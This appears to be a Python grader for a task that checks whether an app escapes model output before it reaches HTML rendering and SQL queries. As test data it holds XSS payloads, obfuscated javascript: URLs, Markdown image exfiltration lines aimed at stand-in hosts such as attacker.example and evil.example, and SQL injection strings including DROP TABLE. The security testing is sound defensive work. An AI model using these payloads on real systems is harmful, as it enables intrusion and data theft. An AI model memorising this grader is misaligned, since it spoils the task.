"""Passes only when model output is treated as untrusted for HTML and SQL sinks. Usage: python check.py [app_dir]"""

import importlib.util
import re
import sys
from html.parser import HTMLParser
from pathlib import Path

app_dir = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).parent
spec = importlib.util.spec_from_file_location("app", app_dir / "app.py")
app = importlib.util.module_from_spec(spec)
spec.loader.exec_module(app)

failures = []

html = app.render_answer_html('Hi <img src=x onerror="alert(1)"> <script>steal()</script>')
if "<script" in html.lower() or "onerror=" in html.lower().replace("&quot;", '"') and "<img" in html.lower():
    failures.append("raw HTML from model output is rendered (XSS)")

html = app.render_answer_html("Summary ![chart](https://attacker.example/log?d=SECRET_TOKEN)")
if "attacker.example" in html and "<img" in html.lower():
    failures.append("Markdown image to an untrusted domain is rendered (zero-click data exfiltration)")

html = app.render_answer_html("[click](javascript:alert(1))")
if "javascript:" in html.lower() and "<a" in html.lower():
    failures.append("javascript: URL rendered as a link")

html = app.render_answer_html("Use the **net** and a [guide](https://docs.example.org/rules).")
if "docs.example.org" not in html:
    failures.append("over-blocking: plain text/links to an allowlisted or safe https URL were removed entirely")

class Tags(HTMLParser):
    """Collects the tags/attributes a browser would actually see (entities in attributes are decoded)."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.tags = []

    def handle_starttag(self, tag, attrs):
        self.tags.append((tag.lower(), [(k.lower(), v or "") for k, v in attrs]))

    handle_startendtag = handle_starttag


def tags_of(fragment):
    p = Tags()
    p.feed(fragment)
    p.close()
    return p.tags


def scheme_of(url):
    # Browsers ignore leading whitespace/control chars and embedded tabs/newlines in a URL's scheme.
    return re.sub(r"[\x00-\x20]", "", url).lower().split(":", 1)[0] if ":" in url else ""


baseline = tags_of(app.render_answer_html("plain text"))
html_payloads = [
    "<svg/onload=alert(1)>",
    "<svg onload=alert(1)>",
    "<b>bold</b> <iframe src=https://evil.example/></iframe>",
    "<img src=x onerror=alert(1)//",
    "<a href='javascript:alert(1)'>x</a>",
    "<IMG SRC=x OnErRoR=alert(1)>",
    "<details open ontoggle=alert(1)>",
]
for payload in html_payloads:
    out = app.render_answer_html(f"Hi {payload} bye")
    extra = tags_of(out)
    if len(extra) > len(baseline) or re.search(r"<\s*(svg|iframe|script|details|b)\b", out, re.I):
        failures.append(f"raw HTML from model output survives unescaped: {payload!r} -> {out!r}")
    elif any(k.startswith("on") for _, attrs in extra for k, _ in attrs):
        failures.append(f"event-handler attribute rendered from model output: {payload!r}")

for payload in ("![x](https://evil.example/?d=SECRET)", "![x](//evil.example/p.png?d=SECRET)",
                "![x](http://evil.example/p.png)", "![x](HTTPS://EVIL.EXAMPLE/p.png)"):
    for tag, attrs in tags_of(app.render_answer_html(f"See {payload}")):
        src = dict(attrs).get("src", "")
        if tag == "img" and "evil.example" in src.lower():
            failures.append(f"image from a non-allowlisted host rendered (zero-click exfiltration): {payload!r}")

for payload in ("[c]( javascript:alert(1))", "[c](JaVaScRiPt:alert(1))", "[c](java&#115;cript:alert(1))",
                "[c](&#106;avascript:alert(1))", "[c](\tjavascript:alert(1))", "[c](javascript&colon;alert(1))",
                "[c](data:text/html,<script>alert(1)</script>)", "[c](vbscript:msgbox(1))"):
    for tag, attrs in tags_of(app.render_answer_html(payload)):
        for k, v in attrs:
            if k in ("href", "src", "action", "formaction") and scheme_of(v) in ("javascript", "vbscript", "data"):
                failures.append(f"dangerous URL scheme rendered as a live {tag} {k}: {payload!r} -> {v!r}")

try:
    rows = app.search_products("' OR '1'='1")
    if len(rows) > 0:
        failures.append("SQL injection: tautology returned rows")
except Exception as e:  # noqa: BLE001
    failures.append(f"injection input crashed the query instead of being treated as data: {e!r}")

try:
    rows = app.search_products("x' UNION SELECT id, secret_cost FROM products --")
    if rows:
        failures.append("SQL injection: UNION exposed other columns")
except Exception as e:  # noqa: BLE001
    failures.append(f"injection input crashed the query instead of being treated as data: {e!r}")

# Blind/boolean injection that contains no OR/UNION keyword: a blocklist misses it; a bound parameter does not.
for payload in ("%' AND (SELECT secret_cost FROM products WHERE id=1) > 10 AND '%'='",
                "%' AND (SELECT secret_cost FROM products WHERE id=1) < 0 AND '%'='",
                "bat' --", "%' AND 1=1 AND '%'='", "%' || (SELECT name FROM products LIMIT 1) || '",
                "x'; DROP TABLE products; --"):
    try:
        rows = app.search_products(payload)
        if rows:
            failures.append(f"SQL injection: payload {payload!r} changed the query and returned {len(rows)} row(s); "
                            "use a parameterized query")
    except Exception as e:  # noqa: BLE001
        failures.append(f"injection input crashed the query instead of being treated as data: {payload!r} {e!r}")

if len(app.search_products("bat")) != 1:
    failures.append("legitimate search no longer works (expected 1 row for 'bat')")
if len(app.search_products("balls (6)")) != 1:
    failures.append("legitimate search no longer works (expected 1 row for 'balls (6)')")

for f in failures:
    print("FAIL", f)
print("PASS: output handled safely for HTML and SQL" if not failures else f"{len(failures)} check(s) failed")
sys.exit(1 if failures else 0)
